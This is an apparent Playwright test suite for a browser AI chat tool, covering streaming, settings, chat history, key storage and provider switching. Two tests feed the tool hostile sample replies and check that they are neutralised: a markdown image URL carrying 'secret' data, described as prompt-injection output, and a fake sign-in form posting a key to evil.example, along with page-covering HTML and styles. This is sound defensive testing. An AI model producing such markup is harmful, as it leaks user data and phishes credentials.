import type { Page, Route } from '@playwright/test';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { readFileSync } from 'node:fs';
import { test, expect, openTool, download, allowConsole } from './helpers';

const cors = (req?: { headers: Record<string, string | string[] | undefined> }) => ({
  'access-control-allow-origin': '*',
  'access-control-allow-methods': 'GET, POST, OPTIONS',
  'access-control-allow-headers': String(req?.headers['access-control-request-headers'] ?? '*'),
});
const ev = (type: string, data: object) => `event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`;
const anthropicSse = (text: string[], usage = { input: 12, output: 7 }) =>
  ev('message_start', { message: { id: 'msg_1', type: 'message', role: 'assistant', model: 'claude-opus-5-5', content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: usage.input, output_tokens: 1 } } })
  + ev('content_block_start', { index: 0, content_block: { type: 'text', text: '' } })
  + text.map((t) => ev('content_block_delta', { index: 0, delta: { type: 'text_delta', text: t } })).join('')
  + ev('content_block_stop', { index: 0 })
  + ev('message_delta', { delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: usage.output } })
  + ev('message_stop', {});

/** Mock of the Anthropic API at its real address; replies echo the last user message. */
async function mockAnthropic(page: Page) {
  const bodies: any[] = [];
  const headers: Record<string, string>[] = [];
  await page.route('https://api.anthropic.com/**', async (route: Route) => {
    const r = route.request();
    const h = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': 'GET, POST, OPTIONS' };
    if (r.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: h });
    headers.push(r.headers());
    if (r.url().includes('/v1/models')) {
      return route.fulfill({ status: 200, headers: { ...h, 'content-type': 'application/json' }, body: JSON.stringify({
        data: [
          { type: 'model', id: 'claude-fable-5-2', display_name: 'A', created_at: '2026-11-01T00:00:00Z', max_tokens: 128000 },
          { type: 'model', id: 'claude-opus-5-5', display_name: 'B', created_at: '2026-10-01T00:00:00Z', max_tokens: 128000 },
          { type: 'model', id: 'claude-haiku-4-5', display_name: 'C', created_at: '2025-10-01T00:00:00Z', max_tokens: 64000 },
        ], has_more: false, first_id: 'claude-fable-5-2', last_id: 'claude-haiku-4-5' }) });
    }
    const body = JSON.parse(r.postData()!);
    bodies.push(body);
    const last = body.messages.at(-1);
    const said = typeof last.content === 'string' ? last.content : last.content.filter((b: any) => b.type === 'text').map((b: any) => b.text).join(' ');
    return route.fulfill({ status: 200, headers: { ...h, 'content-type': 'text/event-stream' }, body: anthropicSse(['You said: ', `**${said}**`]) });
  });
  return { bodies, headers };
}

async function open(page: Page, key = 'sk-test') {
  await openTool(page, 'ai-chat');
  await expect(page.getByTestId('network-note')).toBeVisible();
  await expect(page.getByTestId('provider-warning')).toContainText('can read everything you send it');
  if (key) await page.locator('#ai-key').fill(key);
}
async function say(page: Page, text: string) {
  await page.locator('#ai-input').fill(text);
  await page.locator('#ai-input').press('Enter');
}

/** A real streaming server, so the test can hold the stream open between chunks. */
async function streamingServer() {
  let release: () => void = () => {};
  const gate = new Promise<void>((r) => (release = r));
  const seen: { url: string; headers: http.IncomingHttpHeaders; body: any }[] = [];
  const server = http.createServer((req, res) => {
    if (req.method === 'OPTIONS') { res.writeHead(204, cors(req)); res.end(); return; }
    let raw = '';
    req.on('data', (c) => (raw += c));
    req.on('end', async () => {
      seen.push({ url: req.url!, headers: req.headers, body: raw ? JSON.parse(raw) : null });
      res.writeHead(200, { ...cors(req), 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
      if (req.url === '/v1/messages') {
        const parts = anthropicSse(['First part. ', 'Second part.']).split('\n\n').filter(Boolean).map((p) => p + '\n\n');
        res.write(parts.slice(0, 3).join(''));   // start + block start + first delta
        await gate;
        res.write(parts.slice(3).join(''));
      } else {
        const chunk = (d: object) => `data: ${JSON.stringify(d)}\n\n`;
        res.write(chunk({ model: 'local-model', choices: [{ index: 0, delta: { content: 'First part. ' } }] }));
        await gate;
        res.write(chunk({ model: 'local-model', choices: [{ index: 0, delta: { content: 'Second part.' }, finish_reason: 'stop' }] }));
        res.write(chunk({ model: 'local-model', choices: [], usage: { prompt_tokens: 9, completion_tokens: 4 } }));
        res.write('data: [DONE]\n\n');
      }
      res.end();
    });
    req.on('close', () => {});
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  return { url, seen, release, close: () => { release(); server.closeAllConnections(); server.close(); } };
}

async function setConnection(page: Page, adapter: 'anthropic' | 'openai', baseUrl: string) {
  await page.getByRole('button', { name: 'Connections' }).click();
  await page.locator('#ai-p-adapter').selectOption(adapter);
  await page.locator('#ai-p-url').fill(baseUrl);
}

for (const adapter of ['anthropic', 'openai'] as const) {
  test(`${adapter}: streams incrementally, sends settings, and Stop keeps the partial reply`, async ({ page }) => {
    const srv = await streamingServer();
    try {
      await open(page);
      await setConnection(page, adapter, adapter === 'anthropic' ? srv.url : `${srv.url}/v1`);
      await page.locator('#ai-model').fill(adapter === 'anthropic' ? 'claude-opus-5-5' : 'local-model');
      await page.locator('.ai-settings summary').click();
      await page.locator('#ai-system').fill('Be brief.');
      await page.locator('#ai-temp').fill('0.3');
      await page.locator('#ai-max').fill('500');
      await say(page, 'Hello there');

      const reply = page.getByTestId('msg-assistant');
      await expect(reply).toContainText('First part.');
      await expect(reply).not.toContainText('Second part.');
      await expect(page.getByRole('button', { name: 'Stop' })).toBeVisible();

      const req = srv.seen.at(-1)!;
      if (adapter === 'anthropic') {
        expect(req.url).toBe('/v1/messages');
        expect(req.headers['anthropic-dangerous-direct-browser-access']).toBe('true');
        expect(req.headers.authorization ?? `Bearer ${req.headers['x-api-key']}`).toBe('Bearer sk-test');
        expect(req.headers['anthropic-beta']).toBe('server-side-fallback-2026-07-01');
        expect(req.body).toMatchObject({ fallbacks: 'default', model: 'claude-opus-5-5', system: 'Be brief.', temperature: 0.3, max_tokens: 500, stream: true, messages: [{ role: 'user', content: 'Hello there' }] });
      } else {
        expect(req.url).toBe('/v1/chat/completions');
        expect(req.headers.authorization).toBe('Bearer sk-test');
        expect(req.body).toMatchObject({ model: 'local-model', temperature: 0.3, max_tokens: 500, stream: true, messages: [{ role: 'system', content: 'Be brief.' }, { role: 'user', content: 'Hello there' }] });
      }

      await page.keyboard.press('Escape');
      await expect(reply).toContainText('Stopped.');
      await expect(reply).toContainText('First part.');
      await expect(page.getByRole('button', { name: 'Send' })).toBeVisible();
      srv.release();

      // A full reply this time; usage is shown.
      await say(page, 'Again');
      await expect(page.getByTestId('msg-assistant').last()).toContainText('First part.');
      srv.release();
      await expect(page.getByTestId('msg-assistant').last()).toContainText('Second part.');
      await expect(page.getByTestId('msg-assistant').last()).toContainText(adapter === 'anthropic' ? '12 in · 7 out tokens' : '9 in · 4 out tokens');
    } finally { srv.close(); }
  });
}

test('temperature and token limit with a decimal comma, and back to the default', async ({ page }) => {
  const { bodies } = await mockAnthropic(page);
  await page.goto('/tools/ai-chat/?lang=de', { waitUntil: 'networkidle' });
  await page.locator('#ai-key').fill('sk-test');
  await page.locator('.ai-settings summary').click();
  await page.locator('#ai-temp').pressSequentially('0,7');
  await page.locator('#ai-max').pressSequentially('1.500');
  await say(page, 'one');
  await expect.poll(() => bodies.length).toBe(1);
  expect(bodies[0]).toMatchObject({ temperature: 0.7, max_tokens: 1500 });
  await expect(page.locator('#ai-temp')).toHaveValue('0,7');
  await expect(page.locator('#ai-input')).toBeFocused();
  await page.locator('#ai-temp').fill('9');
  await expect(page.locator('#ai-temp')).toHaveAttribute('aria-invalid', 'true');
  await page.locator('#ai-temp').fill('');
  await page.locator('#ai-max').fill('');
  await say(page, 'two');
  await expect.poll(() => bodies.length).toBe(2);
  expect(bodies[1]).not.toHaveProperty('temperature');
  expect(bodies[1].max_tokens).toBe(64000);
});

test('models list picks the default model; edit makes a branch; retry; markdown and code copy', async ({ page }) => {
  const { bodies } = await mockAnthropic(page);
  await open(page);
  await page.locator('#ai-model').fill('');
  await page.getByRole('button', { name: 'Load models' }).click();
  await expect(page.locator('#ai-model')).toHaveValue('claude-opus-5-5');

  await say(page, 'one');
  await expect(page.getByTestId('msg-assistant')).toContainText('You said: one');
  await expect(page.getByTestId('msg-assistant').locator('strong')).toHaveText('one');
  expect(bodies[0].max_tokens).toBe(64000);
  await say(page, 'two');
  await expect(page.getByTestId('msg-assistant').nth(1)).toContainText('You said: two');
  expect(bodies[1].messages).toHaveLength(3);

  // Edit the first message: a new branch from that point.
  await page.getByTestId('msg-user').first().getByRole('button', { name: 'Edit' }).click();
  await page.getByLabel('Edit message').fill('uno');
  await page.getByRole('button', { name: 'Save and send' }).click();
  await expect(page.getByTestId('msg-assistant')).toHaveCount(1);
  await expect(page.getByTestId('msg-assistant')).toContainText('You said: uno');
  expect(bodies.at(-1).messages).toEqual([{ role: 'user', content: 'uno' }]);
  await expect(page.getByTestId('msg-user').getByText('2/2')).toBeVisible();

  // Back to the first version, with its whole thread.
  await page.getByRole('button', { name: 'Previous version' }).click();
  await expect(page.getByTestId('msg-user')).toHaveCount(2);
  await expect(page.getByTestId('msg-assistant').nth(1)).toContainText('You said: two');

  // Retry the last answer: a sibling of it.
  await page.getByRole('button', { name: 'Retry' }).click();
  await expect(page.getByTestId('msg-assistant').nth(1).getByText('2/2')).toBeVisible();
  expect(bodies.at(-1).messages.at(-1)).toEqual({ role: 'user', content: 'two' });
});

test('chats persist across reload; rename, search, export and import round-trip', async ({ page }) => {
  await mockAnthropic(page);
  await open(page);
  await say(page, 'Remember the tide tables');
  await expect(page.getByTestId('msg-assistant')).toContainText('You said');
  await page.getByRole('button', { name: 'New chat' }).click();
  await say(page, 'Second chat here');
  await expect(page.getByTestId('msg-assistant')).toContainText('Second chat here');

  await page.reload();
  await expect(page.locator('.ai-conv')).toHaveCount(2);
  await expect(page.getByTestId('msg-user')).toContainText('Second chat here');
  await page.locator('.ai-conv', { hasText: 'Remember the tide tables' }).click();
  await expect(page.getByTestId('msg-user')).toContainText('Remember the tide tables');

  await page.getByRole('button', { name: 'Rename Remember the tide tables' }).click();
  await page.getByLabel('Chat name').fill('Tides');
  await page.getByLabel('Chat name').press('Enter');
  await page.getByLabel('Search conversations').fill('tide');
  await expect(page.locator('.ai-conv')).toHaveText(['Tides']);
  await page.getByLabel('Search conversations').fill('');

  const { path: md } = await download(page, async () => { await page.locator('.ai-settings summary').click(); await page.getByRole('button', { name: 'Export Markdown' }).click(); });
  const text = readFileSync(md, 'utf8');
  expect(text).toContain('# Tides');
  expect(text).toContain('## You\n\nRemember the tide tables');

  const { path: json } = await download(page, () => page.getByRole('button', { name: 'Export all' }).click());
  page.on('dialog', (d) => d.accept());
  for (const name of ['Tides', 'Second chat here']) await page.getByRole('button', { name: `Delete ${name}` }).click();
  await expect(page.locator('.ai-conv')).toHaveCount(0);
  await page.locator('.ai-io input[type=file]').setInputFiles(json);
  await expect(page.locator('.ai-conv')).toHaveCount(2);
  await page.locator('.ai-conv', { hasText: 'Tides' }).click();
  await expect(page.getByTestId('msg-assistant')).toContainText('You said: Remember the tide tables');
});

test('keys: session only unless saved; forget all keys', async ({ page }) => {
  await open(page, 'sk-secret');
  const where = () => page.evaluate(() => ({
    local: Object.entries(localStorage).filter(([k]) => k.startsWith('pa:ai:key:')).map(([, v]) => v),
    session: Object.entries(sessionStorage).filter(([k]) => k.startsWith('pa:ai:key:')).map(([, v]) => v),
    profiles: localStorage.getItem('pa:ai:profiles') ?? '',
  }));
  let w = await where();
  expect(w.local).toEqual([]);
  expect(w.session).toEqual(['sk-secret']);
  expect(w.profiles).not.toContain('sk-secret');

  await page.getByLabel('Save the key in this browser').check();
  w = await where();
  expect(w.local).toEqual(['sk-secret']);
  expect(w.session).toEqual([]);

  await page.getByRole('button', { name: 'Connections' }).click();
  await page.getByRole('button', { name: 'Forget all keys' }).click();
  w = await where();
  expect(w.local).toEqual([]);
  expect(w.session).toEqual([]);
  await expect(page.locator('#ai-key')).toHaveValue('');
});

test('CORS-style failures are explained, with local-server settings', async ({ page, errors }) => {
  await page.route('https://llm.example.test/**', (r) => r.abort('failed'));
  await page.route('http://localhost:11434/**', (r) => r.abort('failed'));
  await open(page);
  await setConnection(page, 'openai', 'https://llm.example.test/v1');
  await page.locator('#ai-model').fill('m');
  await say(page, 'hi');
  await expect(page.locator('.api-fail')).toContainText('CORS');
  await expect(page.locator('.api-fail')).toContainText('run a model locally');
  await expect(page.getByTestId('msg-assistant')).toContainText('readable reply');

  await page.getByRole('button', { name: 'Ollama (local)' }).click();
  await expect(page.locator('#ai-key')).toHaveCount(0); // keyless
  await page.locator('#ai-model').fill('llama');
  await say(page, 'hi');
  await expect(page.locator('.api-fail')).toContainText(`OLLAMA_ORIGINS=${new URL(page.url()).origin}`);
  await expect(page.locator('.api-fail')).toContainText('Enable CORS');
  allowConsole(errors, /ERR_FAILED|Failed to fetch/);
});

test('an error in the middle of a reply is the server’s own, not a CORS problem', async ({ page }) => {
  const h = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'content-type': 'text/event-stream' };
  const answer = (body: string) => (r: Route) => (r.request().method() === 'OPTIONS' ? r.fulfill({ status: 204, headers: h }) : r.fulfill({ status: 200, headers: h, body }));
  await page.route('https://llm.example.test/**', answer('data: {"choices":[{"delta":{"content":"Half of"}}]}\n\ndata: {"error":{"message":"Out of memory on the server"}}\n\n'));
  await page.route('https://api.anthropic.com/**', answer(`${anthropicSse(['Half of']).split('event: content_block_stop')[0]}event: error\ndata: {"type":"error","error":{"type":"overloaded_error","message":"Overloaded now"}}\n\n`));
  await open(page);
  await say(page, 'hi');
  await expect(page.locator('.api-fail')).toContainText('Overloaded now');
  await expect(page.locator('.api-fail')).not.toContainText('CORS');
  await expect(page.getByTestId('msg-assistant')).toContainText('Half of');
  await expect(page.getByTestId('msg-assistant')).toContainText('The server stopped with an error.');
  await setConnection(page, 'openai', 'https://llm.example.test/v1');
  await say(page, 'again');
  await expect(page.locator('.api-fail')).toContainText('Out of memory on the server');
  await expect(page.locator('.api-fail')).not.toContainText('CORS');
});

test('attachments: text inlined, images as image blocks; phone fit', async ({ page }) => {
  const { bodies } = await mockAnthropic(page);
  await page.setViewportSize({ width: 390, height: 800 });
  await open(page);
  const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
  await page.locator('.ai-composer input[type=file]').setInputFiles([
    { name: 'notes.txt', mimeType: 'text/plain', buffer: Buffer.from('line one\nline two') },
    { name: 'dot.png', mimeType: 'image/png', buffer: png },
  ]);
  await expect(page.getByRole('button', { name: 'Remove notes.txt' })).toBeVisible();
  await say(page, 'What is in these?');
  await expect(page.getByTestId('msg-assistant')).toContainText('You said');
  const content = bodies[0].messages[0].content;
  expect(content[0]).toEqual({ type: 'text', text: 'File: notes.txt\n```\nline one\nline two\n```' });
  expect(content[1]).toMatchObject({ type: 'image', source: { type: 'base64', media_type: 'image/png' } });
  expect(content[2]).toEqual({ type: 'text', text: 'What is in these?' });
  await expect(page.getByAltText('dot.png')).toBeVisible();
  expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
});

test('an image in a reply is a link, not a request to the site it is on', async ({ page }) => {
  const asked: string[] = [];
  await page.route(/\.example\//, (r) => { asked.push(r.request().url()); return r.abort(); });
  await mockAnthropic(page);
  await open(page);
  // A document or web page can make a model write this, with private text in the address.
  await say(page, 'x** ![Chart](https://img.example/a.png?q=secret) **y');
  const reply = page.getByTestId('msg-assistant');
  await expect(reply.getByRole('link', { name: 'Chart' })).toHaveAttribute('href', 'https://img.example/a.png?q=secret');
  await expect(reply.locator('img[src]')).toHaveCount(0);
  await page.waitForTimeout(300);
  expect(asked).toEqual([]);
});

test('a file with a chat that has no messages is refused, and the page stays', async ({ page }) => {
  await openTool(page, 'ai-chat');
  await page.locator('.ai-io input[type=file]').setInputFiles({ name: 'x.json', mimeType: 'application/json', buffer: Buffer.from('[{"id":"a","title":"T","leaf":"1","nodes":null}]') });
  await expect(page.locator('.api-fail')).toContainText('export');
  await expect(page.locator('#ai-input')).toBeVisible();
});

/** Opens AI Chat with these connections, and answers for every address with "ok" (OpenAI style). */
async function openWith(page: Page, profiles: object[]) {
  const sent: { url: string; auth: string | undefined; body: any }[] = [];
  await page.route(/^https?:\/\/[^/]*\.test[:/]/, (route) => {
    const r = route.request();
    if (r.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors() });
    sent.push({ url: r.url(), auth: r.headers().authorization, body: r.postData() ? JSON.parse(r.postData()!) : null });
    if (r.url().endsWith('/models')) return route.fulfill({ headers: cors(), json: { data: [{ id: 'm' }] } });
    return route.fulfill({ headers: { ...cors(), 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ model: 'm', choices: [{ index: 0, delta: { content: 'ok' }, finish_reason: 'stop' }] })}\n\ndata: [DONE]\n\n` });
  });
  await page.addInitScript((p) => { if (!localStorage.getItem('pa:ai:profiles')) localStorage.setItem('pa:ai:profiles', JSON.stringify(p)); }, profiles);
  await openTool(page, 'ai-chat');
  return sent;
}
const conn = (id: string, extra = {}) => ({ id, name: `Server ${id}`, adapter: 'openai', baseUrl: `https://${id}.test/v1`, model: 'm', ...extra });

test('a reply can’t show a form, or cover or restyle the page', async ({ page }) => {
  const srv = http.createServer((req, res) => {
    if (req.method === 'OPTIONS') { res.writeHead(204, cors(req)); res.end(); return; }
    const text = [
      '<div class="tb-toast md-copy" id="ai-key" style="position:fixed;inset:0;z-index:9999">over the page</div>',
      '<form action="https://evil.example/"><p>Please sign in again</p><input name="key"><textarea></textarea><select><option>x</option></select><button>Continue</button></form>',
      '<style>.ai-composer{display:none}</style>', '<dialog open>in a dialog</dialog>', '- [x] done', '```js\nconst a = 1;\n```',
    ].join('\n\n');
    res.writeHead(200, { ...cors(req), 'content-type': 'text/event-stream' });
    res.end(anthropicSse([text]));
  });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', r));
  try {
    await open(page);
    await setConnection(page, 'anthropic', `http://127.0.0.1:${(srv.address() as AddressInfo).port}`);
    await say(page, 'hi');
    const msg = page.getByTestId('msg-assistant');
    await expect(msg).toContainText('Please sign in again'); // the words stay
    await expect(msg).toContainText('in a dialog');
    await expect(msg.locator('form, style, dialog, textarea, select, input:not([type="checkbox"]), [style], [id], .tb-toast')).toHaveCount(0);
    await expect(msg.getByRole('button', { name: 'Continue' })).toHaveCount(0);
    await expect(msg.getByRole('checkbox')).toBeDisabled();
    await expect(msg.locator('.md-code .md-copy')).toBeVisible(); // the tool's own button still works
    await expect(msg.locator('pre [class^="hljs"]').first()).toBeVisible();
    await expect(page.locator('#ai-input')).toBeVisible();
  } finally { srv.close(); }
});

test('a chat deleted while its reply is coming stays deleted', async ({ page }) => {
  const srv = await streamingServer();
  try {
    await open(page);
    await setConnection(page, 'anthropic', srv.url);
    await say(page, 'Secret plans');
    await expect(page.getByTestId('msg-assistant')).toContainText('First part.');
    await page.getByRole('button', { name: 'Stop' }).click(); // a chat is listed once it has a reply
    await say(page, 'More of them');
    await expect(page.getByTestId('msg-assistant').nth(1)).toContainText('First part.');
    page.on('dialog', (d) => d.accept());
    await page.getByRole('button', { name: 'Delete Secret plans' }).click();
    await expect(page.locator('.ai-conv')).toHaveCount(0);
    srv.release();
    await page.waitForTimeout(500);
    await expect(page.locator('.ai-conv')).toHaveCount(0);
    await page.reload();
    await expect(page.locator('#ai-input')).toBeVisible();
    await expect(page.locator('.ai-side')).toContainText('Your chats are kept in this browser.');
  } finally { srv.close(); }
});

test('only addresses on this device are called local', async ({ page }) => {
  await open(page);
  await setConnection(page, 'openai', 'http://localhost:1234/v1');
  const local = await page.getByTestId('provider-warning').innerText();
  for (const u of ['http://127.0.0.1:1234/v1', 'http://[::1]:1234/v1']) {
    await page.locator('#ai-p-url').fill(u);
    await expect(page.getByTestId('provider-warning')).toHaveText(local);
  }
  for (const u of ['https://localhost.example.com/v1', 'https://127.evil.example/v1', 'https://localhostess.example/v1']) {
    await page.locator('#ai-p-url').fill(u);
    await expect(page.getByTestId('provider-warning')).toContainText('can read everything you send it');
  }
});

test('a chat never moves to another provider by itself', async ({ page }) => {
  const sent = await openWith(page, [conn('one', { keyless: true }), conn('two', { keyless: true })]);
  await say(page, 'for one only');
  await expect(page.getByTestId('msg-assistant')).toContainText('ok');
  await expect(page.getByTestId('network-note')).toContainText('the whole chat');
  page.on('dialog', (d) => d.accept());
  await page.getByRole('button', { name: 'Connections' }).click();
  await page.getByRole('button', { name: 'Delete this connection' }).click();

  for (const reload of [false, true]) {
    if (reload) await page.reload();
    await expect(page.getByTestId('ai-moved')).toContainText('Choose one above');
    await expect(page.getByRole('button', { name: 'Retry' })).toBeDisabled();
    await expect(page.getByRole('button', { name: 'Edit', exact: true })).toBeDisabled();
    await say(page, 'more');
    await expect(page.getByRole('button', { name: 'Send' })).toBeDisabled();
  }
  expect(sent.every((s) => s.url.startsWith('https://one.test/'))).toBe(true);

  await page.locator('#ai-profile').selectOption({ label: 'Server two' });
  await expect(page.getByTestId('ai-moved')).toContainText('sends the whole chat to Server two');
  await say(page, 'go on');
  await expect(page.getByTestId('msg-assistant')).toHaveCount(2);
  await expect(page.getByTestId('ai-moved')).toHaveCount(0);
  expect(sent.at(-1)!.url).toContain('https://two.test/');
});

test('the first connection is still the chat’s own after a reload', async ({ page }) => {
  await mockAnthropic(page);
  await open(page);
  await say(page, 'hello');
  await expect(page.getByTestId('msg-assistant')).toContainText('You said');
  await page.reload();
  await expect(page.getByTestId('msg-user')).toContainText('hello');
  await expect(page.getByTestId('ai-moved')).toHaveCount(0);
  await expect(page.locator('#ai-key')).toHaveValue('sk-test');
});

test('a connection that needs no key is sent none', async ({ page }) => {
  await page.addInitScript(() => localStorage.setItem('pa:ai:key:one', 'sk-old'));
  const sent = await openWith(page, [conn('one', { keyless: true })]);
  await page.getByRole('button', { name: 'Load models' }).click();
  await expect.poll(() => sent.length).toBe(1);
  await say(page, 'hi');
  await expect(page.getByTestId('msg-assistant')).toContainText('ok');
  expect(sent.length).toBeGreaterThan(1);
  expect(sent.filter((s) => s.auth?.includes('sk-old'))).toEqual([]);
});

test('“Forget all keys” reaches other open tabs', async ({ page, context }) => {
  await openWith(page, [conn('one')]);
  await page.locator('#ai-key').fill('sk-first-tab');
  const other = await context.newPage();
  await openTool(other, 'ai-chat');
  await other.getByRole('button', { name: 'Connections' }).click();
  await other.getByRole('button', { name: 'Forget all keys' }).click();
  await expect(page.locator('#ai-key')).toHaveValue('');
  // Also after a reload, when only the tab's own storage could bring it back.
  await page.reload();
  await expect(page.locator('#ai-input')).toBeVisible();
  await expect(page.locator('#ai-key')).toHaveValue('');
});
